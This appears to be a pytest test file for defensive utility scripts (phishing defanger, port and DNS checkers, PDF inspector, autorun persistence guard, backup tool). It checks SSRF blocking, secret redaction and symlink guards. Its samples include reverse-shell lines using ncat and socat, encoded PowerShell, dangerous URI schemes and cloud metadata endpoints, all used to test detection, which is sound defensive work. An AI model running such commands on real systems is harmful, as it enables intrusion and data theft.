
    old_ts = time.time() - (5 * 86400)
    os.utime(aged_file, (old_ts, old_ts))
    os.utime(aged_dir, (old_ts, old_ts))
    res = cleaner.clean_directory(str(staging), dry_run=False, older_than_days=1)
    assert res["items_matched"] >= 1
    assert not aged_dir.exists()
    assert keep_file.read_text(encoding="utf-8") == "KEEP_INTACT"
    with pytest.raises(ValueError):
        cleaner.run_cleaner(older_than_days=True)

    c_json = json.dumps({"win": r"C:\Users\abdelrahman\AppData", "nix": "/home/abdelrahman/.cache"})
    c_red = cleaner._scrub_user_path(c_json)
    assert json.loads(c_red) == {"win": r"C:\Users\[REDACTED-USER]\AppData", "nix": "/home/[REDACTED-USER]/.cache"}
    assert cleaner._scrub_user_path(c_red) == c_red

    phishing = _load_script("02_phishing_link_defanger.py")
    hex_res = phishing.analyze_and_defang_url("http://0x7f000001/login")
    dword_res = phishing.analyze_and_defang_url("http://2852039166/verify")
    assert "Host is a raw IP address instead of domain name" in hex_res["suspicious_flags"]
    assert "Host is a raw IP address instead of domain name" in dword_res["suspicious_flags"]
    assert hex_res["risk_level"] == "SUSPICIOUS / HIGH"

    bom_list = tmp_path / "urls_bom.txt"
    bom_list.write_text("# comment header\nhttps://accounts.google.com/login\n", encoding="utf-8-sig")
    bom_rows = phishing.defang_file(str(bom_list))
    assert len(bom_rows) == 1
    assert bom_rows[0]["original"] == "https://accounts.google.com/login"
    assert "\ufeff" not in bom_rows[0]["defanged"]

    p_json = json.dumps(
        {
            "win": r"C:\Users\abdelrahman\Desktop",
            "nix": "/home/abdelrahman/links",
            "sg": "SG.PrefixToken123456.s4",
            "cfg": "token=super_secret_999",
            "secret": "topsecret123",
        }
    )
    p_red = phishing._redact_secrets_and_ips(p_json)
    p_parsed = json.loads(p_red)
    assert p_parsed["win"] == r"C:\Users\[REDACTED-USER]\Desktop"
    assert p_parsed["nix"] == "/home/[REDACTED-USER]/links"
    assert p_parsed["sg"] == "[REDACTED-SECRET]"
    assert p_parsed["cfg"] == "token=[REDACTED-SECRET]"
    assert p_parsed["secret"] == "[REDACTED-SECRET]"
    assert phishing._redact_secrets_and_ips(p_red) == p_red

    portscan = _load_script("06_port_pulse_checker.py")
    for bad_host in (
        "0xa9fea9fe",
        "2852039166",
        "0251.0376.0251.0376",
        "0x00000000",
        "224.0.0.1",
        "imds.localdomain",
        "router.home.arpa",
    ):
        with pytest.raises(ValueError):
            portscan.validate_scan_target(bad_host)
    for bad_timeout in (float("nan"), float("inf"), True, 0.0, -1.0):
        with pytest.raises(ValueError):
            portscan.probe_ports_detailed("127.0.0.1", ports={80: "HTTP"}, timeout=bad_timeout)

    autorun = _load_script("08_autorun_persistence_guard.py")
    assert autorun._deobfuscate_command("iex`(`'hi`')") == "iex('hi')"
    assert autorun.flag_suspicious_autorun('powershell -NoP -W Hidden -e`n`c `(`"ZABlAGYA`"`)')
    a_json = json.dumps(
        {
            "win": r"C:\Users\abdelrahman\run.exe",
            "nix": "/home/abdelrahman/run.sh",
            "sg": "SG.PrefixToken123456.s4",
            "tok": "api_key=my_secret_val",
        }
    )
    a_red = autorun._sanitize_command(a_json)
    a_parsed = json.loads(a_red)
    assert a_parsed["win"] == r"C:\Users\[REDACTED-USER]\run.exe"
    assert a_parsed["nix"] == "/home/[REDACTED-USER]/run.sh"
    assert a_parsed["sg"] == "[REDACTED-SECRET]"
    assert a_parsed["tok"] == "api_key=[REDACTED-SECRET]"
    assert autorun._sanitize_command(a_red) == a_red







def test_cycle293_phishing_parens_dns_ssrf_pdf_schemes_port_whitespace_and_autorun():
    import re
    import socket
    import pytest

    phish = _load_script("02_phishing_link_defanger.py")
    for payload in (
        "ms-officecmd:/ofv%7Cu%7Chttps://evil.example/doc",
        "mhtml:https://evil.example/payload.mht!x",
        "search:query=invoice&crumb=location:https://evil.example/share",
    ):
        res = phish.analyze_and_defang_url(payload)
        assert res["risk_level"] == "SUSPICIOUS / HIGH"

    for tab_url in (
        "https://example.com/\tlogin",
        "https://example.com/%09login",
    ):
        res = phish.analyze_and_defang_url(tab_url)
        assert "Contains CRLF or control-character injection payload" in res["suspicious_flags"]

    assert phish._TOKEN_RE.search("SG.abcdefgh.ijkl") is not None
    w_match = phish._WIN_USER_PATH_RE.search("(C:\\Users\\abdelrahman\\secret.txt)")
    assert w_match is not None and not w_match.group(0).endswith(")")
    l_match = phish._LINUX_HOME_PATH_RE.search("(/home/abdelrahman/secret.txt)")
    assert l_match is not None and not l_match.group(0).endswith(")")

    dns = _load_script("04_fastest_dns_benchmark.py")
    for bad_host in (
        "",
        "8.8.8.8\r\n",
        "8.8.8.8\t",
        "8.8.8.8%09",
        "127.0.0.1 evil",
        "169.254.169.254",
        "100.100.100.200",
        "[fd00:ec2::254]",
        "[::ffff:169.254.169.254]",
        "0.0.0.0",
        "metadata.google.internal",
        "dns.internal",
        "resolver.lan",
        "1.168.192.in-addr.arpa",
    ):
        with pytest.raises(ValueError):
            dns.test_dns_latency(bad_host, port=53, runs=1, timeout=0.2)
        with pytest.raises(ValueError):
            dns.benchmark_servers([("Bad", bad_host)], port=53, runs=1, timeout=0.2)

    for bad_port in (True, False, 0, -1, 65536):
        with pytest.raises(ValueError):
            dns.test_dns_latency("127.0.0.1", port=bad_port, runs=1, timeout=0.2)
    for bad_runs in (True, False, 0, -2):
        with pytest.raises(ValueError):
            dns.test_dns_latency("127.0.0.1", port=53, runs=bad_runs, timeout=0.2)
    for bad_timeout in (True, False, 0, -0.5, float("nan"), float("inf")):
        with pytest.raises(ValueError):
            dns.test_dns_latency("127.0.0.1", port=53, runs=1, timeout=bad_timeout)

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen(4)
        bound_port = srv.getsockname()[1]
        res = dns.benchmark_servers([("Local", "127.0.0.1")], port=bound_port, runs=1, timeout=0.5)
        assert len(res) == 1
        assert res[0]["reachable"] is True

    pdf = _load_script("05_pdf_text_extractor_merger.py")
    for scheme in ("ms-officecmd:", "mhtml:", "search:"):
        assert scheme in pdf._DANGEROUS_URI_SCHEMES
    pw = pdf._WIN_USER_PATH_RE.search("(C:\\Users\\abdelrahman\\doc.pdf)")
    pl = pdf._LINUX_HOME_PATH_RE.search("(/home/abdelrahman/doc.pdf)")
    assert pw is not None and not pw.group(0).endswith(")")
    assert pl is not None and not pl.group(0).endswith(")")

    port_mod = _load_script("06_port_pulse_checker.py")
    for bad_target in (
        "127.0.0.1\t",
        "127.0.0.1%09",
        "127.0.0.1 --extra",
        "nas.lan",
        "1.0.0.127.in-addr.arpa",
    ):
        with pytest.raises(ValueError):
            port_mod.validate_scan_target(bad_target)
    for bad_p in (True, False, 0, 65536):
        with pytest.raises(ValueError):
            port_mod.check_port_latency("127.0.0.1", bad_p, timeout=0.2)
        with pytest.raises(ValueError):
            port_mod.probe_ports_detailed("127.0.0.1", ports=[bad_p], timeout=0.2)
    with pytest.raises(ValueError):
        port_mod.check_port_latency("127.0.0.1", 80, timeout=float("nan"))

    autorun = _load_script("08_autorun_persistence_guard.py")
    assert autorun._TOKEN_RE.search("SG.abcdefgh.ijkl") is not None
    assert autorun._sanitize_command("(api_key=mysecretvalue123)") == "(api_key=[REDACTED-SECRET])"
    aw = autorun._WIN_USER_PATH_RE.search("(C:\\Users\\abdelrahman\\run.exe)")
    al = autorun._LINUX_HOME_PATH_RE.search("(/home/abdelrahman/run.sh)")
    assert aw is not None and not aw.group(0).endswith(")")
    assert al is not None and not al.group(0).endswith(")")
    assert not re.search(r"abdelrahman", autorun._sanitize_command("cmd (C:\\Users\\abdelrahman\\run.exe)"))


def test_cycle322_0_8_ssrf_prestrip_phish_autorun_quotes_pdf_csv_sorter_backup_and_atomic_io(
    tmp_path, monkeypatch
):
    import json
    import os
    import subprocess
    import sys
    import pytest

    # 1. Port checker: 0.0.0.1 SSRF block, DEL, URL/path delimiters
    port_mod = _load_script("06_port_pulse_checker.py")
    for bad in ("0.0.0.1", "example.org\x7f", "evil.com/path", "evil.com?q=1"):
        with pytest.raises(ValueError):
            port_mod.validate_scan_target(bad)

    # 2. Phishing defanger: pre-strip trailing tab/DEL, ms-word: & file: schemes, symlink file guard
    phish = _load_script("02_phishing_link_defanger.py")
    assert any("CRLF" in f for f in phish.analyze_and_defang_url("https://evil.com\t")["suspicious_flags"])
    assert any("CRLF" in f for f in phish.analyze_and_defang_url("https://evil.com\x7f")["suspicious_flags"])
    assert phish.analyze_and_defang_url("ms-word:ofe|u|https://evil.example/doc.docx")["risk_level"] == "SUSPICIOUS / HIGH"
    assert phish.analyze_and_defang_url("file:///c:/windows/win.ini")["risk_level"] == "SUSPICIOUS / HIGH"

    sym_urls = tmp_path / "sym_urls.txt"
    monkeypatch.setattr(phish.os.path, "islink", lambda p: str(p) == str(sym_urls))
    with pytest.raises(ValueError, match="Refusing symlink"):
        phish.defang_file(str(sym_urls))
    monkeypatch.undo()

    # 3. Autorun guard: empty-quote deobfuscation & bool timeout / null entry resilience
    auto = _load_script("08_autorun_persistence_guard.py")
    assert "encoded_or_bypass_powershell" in auto.flag_suspicious_autorun('p""o""w""ershell -e\'\'n\'\'c dGVzdA==')
    seen_t = []

    def _fake_check_output(*a, **kw):
        seen_t.append(kw.get("timeout"))
        return json.dumps([None, {"Location": "HKCU", "Name": "Ok", "Command": "notepad.exe"}])

    monkeypatch.setattr(auto.subprocess, "check_output", _fake_check_output)
    entries = auto.get_startup_entries(timeout=True)  # type: ignore[arg-type]
    assert seen_t == [15]
    assert len(entries) == 1
    monkeypatch.undo()

    # 4. PDF toolkit: /FileAttachment, /Screen, /PieceInfo, ms-word: URI & symlink rejection
    pdf_mod = _load_script("05_pdf_text_extractor_merger.py")
    rich_pdf = tmp_path / "c322_triggers.pdf"
    rich_pdf.write_bytes(
        b"%PDF-1.4\n1 0 obj<</Type/Page/PieceInfo<</Tag(x)>>>>endobj\n"
        b"2 0 obj<</Subtype/FileAttachment>>endobj\n"
        b"3 0 obj<</Subtype/Screen>>endobj\n"
        b"4 0 obj<</S/URI/URI(ms-word:https://evil.example/d.docx)>>endobj\n%%EOF"
    )
    info = pdf_mod.inspect_pdf_metadata(str(rich_pdf))
    assert {"file_attachment", "screen_media", "piece_info_metadata", "dangerous_uri"} <= set(info["risk_indicators"])
    monkeypatch.setattr(pdf_mod.os.path, "islink", lambda p: str(p) == str(rich_pdf))
    with pytest.raises(ValueError, match="Unsafe or symlink"):
        pdf_mod.inspect_pdf_metadata(str(rich_pdf))
    monkeypatch.undo()

    # 5. CSV deduper: atomic write & symlink rejection
    dedup = _load_script("07_csv_excel_deduper.py")
    src_csv = tmp_path / "in.csv"
    out_csv = tmp_path / "out.csv"
    src_csv.write_text("email,name\na@example.com,Ali\na@example.com,Ali\n", encoding="utf-8")
    res_csv = dedup.clean_csv(str(src_csv), str(out_csv))
    assert res_csv is not None and res_csv["clean_rows"] == 1
    assert not list(tmp_path.glob(".csv_clean_*.tmp"))
    monkeypatch.setattr(dedup.os.path, "islink", lambda p: str(p) == str(out_csv))
    with pytest.raises(ValueError, match="Refusing symlink"):
        dedup.clean_csv(str(src_csv), str(out_csv))
    monkeypatch.undo()

    # 6. Top-level NTFS junction / symlink guards in sorter, backup & cleaner
    sorter = _load_script("03_smart_folder_sorter.py")
    backup = _load_script("10_smart_file_backup.py")
    cleaner = _load_script("01_win_turbo_cleaner.py")
    real_dir = tmp_path / "real_folder"
    real_dir.mkdir()
    (real_dir / "note.txt").write_text("ok", encoding="utf-8")
    j_dir = tmp_path / "junction_folder"
    if sys.platform == "win32":
        subprocess.run(
            ["cmd.exe", "/c", "mklink", "/J", str(j_dir), str(real_dir)],
            check=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
    else:
        os.symlink(real_dir, j_dir, target_is_directory=True)

    with pytest.raises(ValueError, match="junction"):
        sorter.organize_folder(str(j_dir), dry_run=True, quiet=True)
    with pytest.raises(ValueError, match="junction"):
        sorter.undo_sort(str(j_dir))
    with pytest.raises(ValueError, match="junctions"):
        backup.run_backup(str(j_dir), str(tmp_path / "dst"), quiet=True)
    with pytest.raises(ValueError, match="junctions"):
        backup.verify_backup(str(real_dir), str(j_dir), quiet=True)
    assert cleaner._is_reparse_point(str(tmp_path / "missing_temp_xyz")) is False
    assert cleaner._is_reparse_point(str(j_dir)) is True


def test_cycle340_reparse_tag_precision_size_caps_fsync_backup_mkstemp_and_script_guards(
    tmp_path, monkeypatch
):
    import os
    import types
    import pytest

    cleaner = _load_script("01_win_turbo_cleaner.py")
    phish = _load_script("02_phishing_link_defanger.py")
    sorter = _load_script("03_smart_folder_sorter.py")
    dns = _load_script("04_fastest_dns_benchmark.py")
    pdf = _load_script("05_pdf_text_extractor_merger.py")
    port_mod = _load_script("06_port_pulse_checker.py")
    dedup = _load_script("07_csv_excel_deduper.py")
    auto = _load_script("08_autorun_persistence_guard.py")
    pwd = _load_script("09_password_entropy_auditor.py")
    backup = _load_script("10_smart_file_backup.py")

    # 1. OneDrive cloud reparse tag (0x9000101A) allowed vs NTFS junction (0xA0000003) blocked across scripts
    fake_lstat = lambda p: types.SimpleNamespace(
        st_mode=0o100644,
        st_file_attributes=0x400,
        st_reparse_tag=0x9000101A if "onedrive" in str(p) else (0xA0000003 if "junction" in str(p) else 0),
    )
    od_path = str(tmp_path / "onedrive_doc.dat")
    jn_path = str(tmp_path / "junction_doc.dat")
    for mod, fn_name in (
        (cleaner, "_is_reparse_point"),
        (phish, "_is_reparse_or_symlink"),
        (sorter, "_is_reparse_or_symlink"),
        (pdf, "_is_symlink_or_reparse"),
        (port_mod, "_is_reparse_or_symlink"),
        (dedup, "_is_symlink_or_reparse"),
        (auto, "_is_reparse_or_symlink"),
        (backup, "_is_reparse_or_symlink"),
    ):
        fn = getattr(mod, fn_name)
        with monkeypatch.context() as mp:
            mp.setattr(mod.os.path, "islink", lambda p: False)
            mp.setattr(mod.os, "lstat", fake_lstat)
            assert fn(od_path) is False
            assert fn(jn_path) is True

    # 2. Extended _KV_SECRET_RE in 02 & 08 + symlinked Startup folder skip in 08
    raw_sec = "https://example.org/?x_auth_token=t1&db_password=s2&smtp_pass=m3&proxy_pass=p4"
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        cleaned = fn(raw_sec)
        for leak in ("t1", "s2", "m3", "p4"):
            assert leak not in cleaned
    startup_sym = tmp_path / "StartupSym"
    startup_sym.mkdir()
    (startup_sym / "evil.bat").write_text("calc.exe", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(auto.os.path, "islink", lambda p: str(p) == str(startup_sym))
        assert auto.scan_startup_folder(str(startup_sym)) == []

    # 3. PDF & CSV size caps + fsync on atomic CSV write
    small_pdf = tmp_path / "tiny.pdf"
    small_pdf.write_bytes(b"%PDF-1.4\n1 0 obj<</Type/Page>>endobj\n%%EOF" + b" " * 32)
    with monkeypatch.context() as mp:
        mp.setattr(pdf, "_MAX_PDF_BYTES", 16)
        with pytest.raises(ValueError, match="maximum allowed size"):
            pdf.inspect_pdf_metadata(str(small_pdf))
        with pytest.raises(ValueError, match="maximum allowed size"):
            pdf.extract_text_simple(str(small_pdf))

    sample_csv = tmp_path / "big.csv"
    sample_csv.write_text("a,b\n1,2\n3,4\n5,6\n7,8\n", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(dedup, "_MAX_TABULAR_BYTES", 8)
        with pytest.raises(ValueError, match="maximum allowed file size"):
            dedup.clean_csv(str(sample_csv))
    fsync_fds = []
    real_fsync = dedup.os.fsync
    with monkeypatch.context() as mp:
        mp.setattr(dedup.os, "fsync", lambda fd: (fsync_fds.append(fd), real_fsync(fd))[1])
        dedup.clean_csv(str(sample_csv), str(tmp_path / "big_out.csv"))
        assert len(fsync_fds) == 1

    # 4. Smart backup skips symlinked destination targets inside backup_dir & cleans mkstemp temp files
    bak_src = tmp_path / "bak_src"
    bak_dst = tmp_path / "bak_dst"
    bak_src.mkdir()
    bak_dst.mkdir()
    (bak_src / "good.txt").write_text("hello", encoding="utf-8")
    (bak_src / "sym_target.txt").write_text("secret", encoding="utf-8")
    sym_dst_file = bak_dst / "sym_target.txt"
    with monkeypatch.context() as mp:
        mp.setattr(backup.os.path, "islink", lambda p: str(p) == str(sym_dst_file))
        bres = backup.run_backup(str(bak_src), str(bak_dst), quiet=True)
        assert bres["copied"] == 1
        assert bres["reparse_skipped"] >= 1
        assert (bak_dst / "good.txt").read_text(encoding="utf-8") == "hello"
        assert not [p for p in bak_dst.iterdir() if p.name.startswith(".bak_")]

    # 5. Type, control-char & corrupt manifest guards across scripts
    with pytest.raises(ValueError):
        phish.analyze_and_defang_url(123)  # type: ignore[arg-type]
    with pytest.raises(ValueError):
        sorter.organize_folder("C:\\bad\x00path", quiet=True)
    corrupt_sort_dir = tmp_path / "corrupt_sort"
    corrupt_sort_dir.mkdir()
    (corrupt_sort_dir / ".sort_manifest.json").write_text("{}", encoding="utf-8")
    with pytest.raises(ValueError, match="Corrupted .sort_manifest.json"):
        sorter.undo_sort(str(corrupt_sort_dir))
    with pytest.raises(ValueError, match="servers must be"):
        dns.benchmark_servers("1.1.1.1")  # type: ignore[arg-type]
    with pytest.raises(ValueError, match="string"):
        port_mod.validate_scan_target(123)  # type: ignore[arg-type]
    with pytest.raises(ValueError, match="Invalid input CSV"):
        dedup.clean_csv(123)  # type: ignore[arg-type]
    with pytest.raises(ValueError, match="string"):
        pwd.evaluate_password(123)  # type: ignore[arg-type]


def test_cycle353_nonnumeric_port_extended_secrets_ancestor_guards_and_lolbin_rules(
    tmp_path: Path,
    monkeypatch,
):
    import os
    import os
    import stat
    from types import SimpleNamespace
    import pytest

    cleaner = _load_script("01_win_turbo_cleaner.py")
    phish = _load_script("02_phishing_link_defanger.py")
    dedup = _load_script("07_csv_excel_deduper.py")
    auto = _load_script("08_autorun_persistence_guard.py")
    backup = _load_script("10_smart_file_backup.py")

    # 1. nonnumeric port + extended secrets + non-str guards + idempotency
    raw = (
        "InvalidURL: nonnumeric port: 'alice:SuperPass99@198.51.100.42' "
        "session_token=sess1 id_token=idt2 csrf_token=csrf3 x-csrf-token: xcsrf4 "
        "proxy_password=p5 smtp_pass=m6"
    )
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        once = fn(raw)
        for leak in ("alice", "SuperPass99", "sess1", "idt2", "csrf3", "xcsrf4", "p5", "m6", "198.51.100.42"):
            assert leak not in once
        assert "[REDACTED-SECRET]" in once
        assert "[REDACTED-IP]" in once
        assert fn(once) == once
        assert fn(None) == ""
        assert fn(12345) == "12345"

    assert cleaner._scrub_user_path(None) == ""
    assert cleaner._scrub_user_path(r"C:\Users\Abdelrahman\AppData") == r"C:\Users\[REDACTED-USER]\AppData"
    assert auto.flag_suspicious_autorun(None) == []  # type: ignore[arg-type]

    # 2. LOLBin URI and reverse-shell detection rule in 08_autorun_persistence_guard
    assert "lolbin_uri_or_reverse_shell" in auto.flag_suspicious_autorun("ms-msdt:/id PCWDiagnostic")
    assert "lolbin_uri_or_reverse_shell" in auto.flag_suspicious_autorun("ncat.exe -e cmd.exe 198.51.100.1 4444")
    assert "lolbin_uri_or_reverse_shell" in auto.flag_suspicious_autorun("socat TCP4:10.0.0.5:4444 EXEC:/bin/sh")

    # 3. Ancestor NTFS junction guards across cleaner, phishing file loader, deduper, autorun startup scan, and smart backup
    safe_dir = tmp_path / "ancestor_dir"
    nested = safe_dir / "nested"
    nested.mkdir(parents=True)
    url_file = nested / "urls.txt"
    url_file.write_text("https://example.org/ok\n", encoding="utf-8")
    csv_in = safe_dir / "in.csv"
    csv_in.write_text("email,name\na@b.com,Alice\n", encoding="utf-8")
    csv_out = nested / "out.csv"
    bak_src = safe_dir / "src"
    bak_src.mkdir()
    (bak_src / "file.txt").write_text("data", encoding="utf-8")
    bak_dst = nested / "dst"

    real_lstat = os.lstat

    def _onedrive_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(safe_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0x9000101A)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as m:
        m.setattr(os, "lstat", _onedrive_lstat)
        assert cleaner._has_reparse_ancestor(str(nested)) is False
        assert phish._has_reparse_ancestor(str(url_file)) is False

    def _junction_parent_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(safe_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as m:
        m.setattr(os, "lstat", _junction_parent_lstat)
        assert cleaner.clean_directory(str(nested), dry_run=True)["items_matched"] == 0
        with pytest.raises(ValueError, match="symlink or reparse"):
            phish.defang_file(str(url_file))
        with pytest.raises(ValueError, match="symlink"):
            dedup.clean_csv(str(csv_in), str(csv_out))
        assert auto.scan_startup_folder(str(nested)) == []
        with pytest.raises(ValueError, match="symlinks or NTFS junctions"):
            backup.run_backup(str(bak_src), str(bak_dst), quiet=True)
        with pytest.raises(ValueError, match="symlinks or NTFS junctions"):
            backup.verify_backup(str(bak_src), str(bak_dst), quiet=True)


def test_cycle380_imds_local_xsrf_zone_ipv6_and_pdf_port_ancestor_guards(tmp_path: Path, monkeypatch):
    """Verify Azure/Oracle/Tencent IMDS + .local blocks, XSRF/csrftoken + bracketed %zone IPv6 scrub, and ancestor junctions."""
    import os
    import os
    import stat
    from types import SimpleNamespace
    import pytest

    phish = _load_script("02_phishing_link_defanger.py")
    dns = _load_script("04_fastest_dns_benchmark.py")
    pdf = _load_script("05_pdf_text_extractor_merger.py")
    port = _load_script("06_port_pulse_checker.py")
    auto = _load_script("08_autorun_persistence_guard.py")

    # 1. Port checker & DNS benchmark block Azure/Oracle/Tencent IMDS and .local/.invalid targets
    for bad_target in (
        "168.63.129.16",
        "192.0.0.192",
        "metadata.azure.internal",
        "metadata.tencentyun.com",
        "nas.local",
        "bad.invalid",
    ):
        with pytest.raises(ValueError, match="Blocked"):
            port.validate_scan_target(bad_target)
        with pytest.raises(ValueError, match="Blocked"):
            dns._validate_dns_target_and_args(bad_target, port=53, runs=1, timeout=0.5)

    # 2. PDF toolkit detects Azure/Oracle/Tencent metadata URIs inside /URI actions
    for imds_uri in (
        "http://168.63.129.16/machine",
        "http://192.0.0.192/opc/v2/instance/",
        "http://metadata.azure.internal/metadata/instance",
        "http://metadata.tencentyun.com/latest/meta-data/",
    ):
        sample_pdf = tmp_path / "imds.pdf"
        sample_pdf.write_bytes(
            b"%PDF-1.4\n1 0 obj << /Type /Page /URI (" + imds_uri.encode("ascii") + b") >> endobj\n%%EOF\n"
        )
        info = pdf.inspect_pdf_metadata(str(sample_pdf))
        assert "metadata_uri" in info["risk_indicators"]

    # 3. Bracketed %zone IPv6 + non-str + X-XSRF-Token / csrftoken redaction parity
    assert port.redact_public_ips(None) == ""
    assert port.redact_public_ips(123) == "123"
    v6_text = "url=https://[2001:db8::1%eth0]:8443/ ok=[fe80::1%eth0]"
    for fn in (port.redact_public_ips, phish._redact_secrets_and_ips):
        scrubbed_v6 = fn(v6_text)
        assert "[[REDACTED-IP]]" not in scrubbed_v6
        assert "[REDACTED-IP]" in scrubbed_v6
        assert "[fe80::1%eth0]" in scrubbed_v6
    xsrf_text = "X-XSRF-Token: xsrfVal77 csrftoken=csrfTok88 x_xsrf_token=xTok99"
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        scrubbed_xsrf = fn(xsrf_text)
        for leak in ("xsrfVal77", "csrfTok88", "xTok99"):
            assert leak not in scrubbed_xsrf

    # 4. Ancestor NTFS junction blocking across PDF toolkit and Port Pulse Checker CLI --out
    gp = tmp_path / "gp_dir"
    sub = gp / "sub"
    sub.mkdir(parents=True)
    nested_pdf = sub / "doc.pdf"
    nested_pdf.write_bytes(b"%PDF-1.4\n%%EOF\n")
    out_json = sub / "port_report.json"
    real_lstat = os.lstat

    def _gp_junction_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(gp):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _gp_junction_lstat)
        assert pdf._has_symlink_or_reparse_ancestor(str(nested_pdf)) is True
        with pytest.raises(ValueError, match="Unsafe or symlink PDF path"):
            pdf.inspect_pdf_metadata(str(nested_pdf))
        with pytest.raises(ValueError, match="Unsafe or symlink PDF path"):
            pdf.extract_text_simple(str(nested_pdf))
        with pytest.raises(ValueError, match="Refusing symlink/reparse output path"):
            port.main(["127.0.0.1", "--ports", "1", "--timeout", "0.1", "--out", str(out_json), "--json"])
        assert not out_json.exists()


def test_cycle_407_apikey_bearer_defanger_stat_guard_file_cap_and_autorun(tmp_path, monkeypatch) -> None:
    """Verify ApiKey/Bearer scrubbing across defanger & autorun, stat.S_ISLNK guards, and 32 MiB defang_file cap."""
    import os
    import stat
    from types import SimpleNamespace
    import pytest

    cleaner = _load_script("01_win_turbo_cleaner.py")
    phish = _load_script("02_phishing_link_defanger.py")
    auto = _load_script("08_autorun_persistence_guard.py")

    sample = (
        "Authorization: ApiKey Secret~Key_987654 "
        "Proxy-Authorization: Bearer tok~Val_12345 "
        "standalone Api-Key standAlone~Key12345 "
        "--api-key cliSecret99"
    )
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        once = fn(sample)
        assert fn(once) == once
        for leak in ("Secret~Key_987654", "tok~Val_12345", "standAlone~Key12345", "cliSecret99"):
            assert leak not in once

    probe = tmp_path / "urls.txt"
    probe.write_text("https://example.com\n", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: SimpleNamespace(st_mode=stat.S_IFLNK | 0o777))
        assert phish._is_reparse_or_symlink(str(probe)) is True
        assert cleaner._is_reparse_point(str(probe)) is True
        assert auto._is_reparse_or_symlink(str(probe)) is True
        mp.setattr(os, "lstat", lambda _p: SimpleNamespace(st_file_attributes=0))
        assert phish._is_reparse_or_symlink(str(probe)) is False
        assert cleaner._is_reparse_point(str(probe)) is False
        assert auto._is_reparse_or_symlink(str(probe)) is False
        mp.setattr(os.path, "getsize", lambda _p: (32 * 1024 * 1024) + 1)
        with pytest.raises(ValueError, match="32 MiB cap"):
            phish.defang_file(str(probe))

    assert "encoded_or_bypass_powershell" in auto.flag_suspicious_autorun("powershell.exe -en SQBFAFgA")


def test_cycle_432_cli_flag_guards_non_secret_fail_closed_and_toctou_across_tools(
    tmp_path, monkeypatch
) -> None:
    """Verify (?<!-) CLI guards, non-secret safety, fail-closed symlinks, S_ISREG defang_file, and backup TOCTOU."""
    import os
    import stat
    from types import SimpleNamespace
    import pytest

    phish = _load_script("02_phishing_link_defanger.py")
    port = _load_script("06_port_pulse_checker.py")
    auto = _load_script("08_autorun_persistence_guard.py")
    backup = _load_script("10_smart_file_backup.py")

    sample = (
        "token=ApiKey Secret~Key_1234 "
        "--token Secret~Key_1234 "
        "-api-key singleHyphen99 "
        "note=the apikey is missing "
        "non-secret value"
    )
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        once = fn(sample)
        assert fn(once) == once
        for leak in ("Secret~Key_1234", "singleHyphen99"):
            assert leak not in once
        assert "token=ApiKey [REDACTED-SECRET]" in once
        assert "--token [REDACTED-SECRET]" in once
        assert "-api-key [REDACTED-SECRET]" in once
        assert "the apikey is missing" in once
        assert "non-secret value" in once

    for bad_path in (None, "", "   ", "bad\x01file.txt"):
        assert phish._is_reparse_or_symlink(bad_path) is True
        assert auto._is_reparse_or_symlink(bad_path) is True
        assert port._is_reparse_or_symlink(bad_path) is True
        assert port._has_reparse_ancestor(bad_path) is True
        assert backup._is_reparse_or_symlink(bad_path) is True

    perm_target = tmp_path / "perm.txt"
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: (_ for _ in ()).throw(PermissionError("blocked")))
        for fn in (
            phish._is_reparse_or_symlink,
            auto._is_reparse_or_symlink,
            port._is_reparse_or_symlink,
            backup._is_reparse_or_symlink,
        ):
            assert fn(str(perm_target)) is True

    urls_file = tmp_path / "urls.txt"
    urls_file.write_text("https://example.org/login\n", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(
            os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFIFO | 0o600, st_file_attributes=0),
        )
        with pytest.raises(ValueError, match="non-regular"):
            phish.defang_file(str(urls_file))

    src_dir = tmp_path / "src"
    bak_dir = tmp_path / "bak"
    src_dir.mkdir()
    bak_dir.mkdir()
    (src_dir / "notes.txt").write_text("important data", encoding="utf-8")
    dst_file = bak_dir / "notes.txt"
    orig_is_rep = backup._is_reparse_or_symlink
    calls = {"dst": 0}

    def _flip_dst_before_replace(p):
        if isinstance(p, str) and os.path.abspath(p) == os.path.abspath(str(dst_file)):
            calls["dst"] += 1
            if calls["dst"] >= 4:
                return True
        return orig_is_rep(p)

    with monkeypatch.context() as mp:
        mp.setattr(backup, "_is_reparse_or_symlink", _flip_dst_before_replace)
        summary = backup.run_backup(str(src_dir), str(bak_dir), quiet=True)
    assert summary["reparse_skipped"] >= 1
    assert not dst_file.exists()
    assert list(bak_dir.glob(".bak_*.tmp")) == []


def test_cycle_454_hyphen_bearer_defanger_toctou_autorun_defender_and_port_dns_pinning(
    tmp_path, monkeypatch
) -> None:
